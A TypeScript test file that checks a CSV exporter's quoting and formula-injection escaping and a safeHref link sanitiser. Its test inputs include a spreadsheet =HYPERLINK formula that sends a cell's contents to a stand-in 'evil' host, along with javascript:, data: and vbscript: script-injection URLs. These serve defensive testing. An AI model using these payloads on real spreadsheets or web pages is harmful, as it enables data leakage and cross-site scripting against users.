// CSV export: RFC 4180 quoting and formula-injection neutralising.
// Run: TSX_TSCONFIG_PATH=./tsconfig.app.json node_modules/.bin/tsx test/csv_check.ts
import { toCsv, escapeCell } from "../src/lib/export";
import { safeHref } from "../src/lib/safeHref";

let failures = 0;
function assert(cond: boolean, msg: string): void {
  if (!cond) { console.error("  FAIL:", msg); failures++; } else console.log("  ok:", msg);
}

console.log("quoting");
const csv = toCsv(
  [
    { key: "q", label: "Query", value: (r: { q: string; c: number }) => r.q },
    { key: "c", label: "Clicks", value: (r: { q: string; c: number }) => r.c },
  ],
  [{ q: "plumber, near me", c: 129 }, { q: 'say "hi"', c: 0 }, { q: "multi\nline", c: 1 }, { q: "cr\ronly", c: -3 }],
);
assert(csv.split("\n")[1] === '"plumber, near me",129', "comma quoted");
assert(csv.includes('"say ""hi""",0'), "quotes doubled");
assert(csv.includes('"multi\nline",1'), "newline quoted");
assert(csv.includes('"cr\ronly",-3'), "a bare CR is quoted, and a negative NUMBER is left alone");

console.log("formula injection");
for (const evil of ["=HYPERLINK(\"https://evil/?\"&A2,\"x\")", "+1+1", "-2+3", "@SUM(A1)", "\t=1", "\r=1"]) {
  const out = escapeCell(evil);
  assert(out.replace(/^"/, "").startsWith("'"), `${JSON.stringify(evil)} → ${JSON.stringify(out)}`);
}
assert(escapeCell("plain text") === "plain text", "ordinary text untouched");
assert(escapeCell(NaN) === "" && escapeCell(Infinity) === "", "NaN/Infinity export as empty, not as the word");

console.log("safeHref");
const cases: [string | null, string | undefined][] = [
  ["https://example.com/a?b=1", "https://example.com/a?b=1"],
  ["example.com/page", "https://example.com/page"],
  ["//example.com/x", "https://example.com/x"],
  ["example.com:8080/x", "https://example.com:8080/x"],
  ["javascript:alert(1)", undefined],
  ["JaVaScRiPt:alert(1)", undefined],
  ["java\tscript:alert(1)", undefined],
  [" javascript:alert(1)", undefined],
  ["javascript:/**/alert(document.domain)", undefined],
  ["data:text/html,<script>alert(1)</script>", undefined],
  ["vbscript:msgbox(1)", undefined],
  ["mailto:a@b.com", undefined],
  ["", undefined],
  [null, undefined],
];
for (const [input, want] of cases) assert(safeHref(input) === want, `safeHref(${JSON.stringify(input)}) → ${JSON.stringify(safeHref(input))}`);

if (failures) { console.error(`\n${failures} FAILURE(S)`); process.exit(1); }
console.log("\nall csv checks passed");
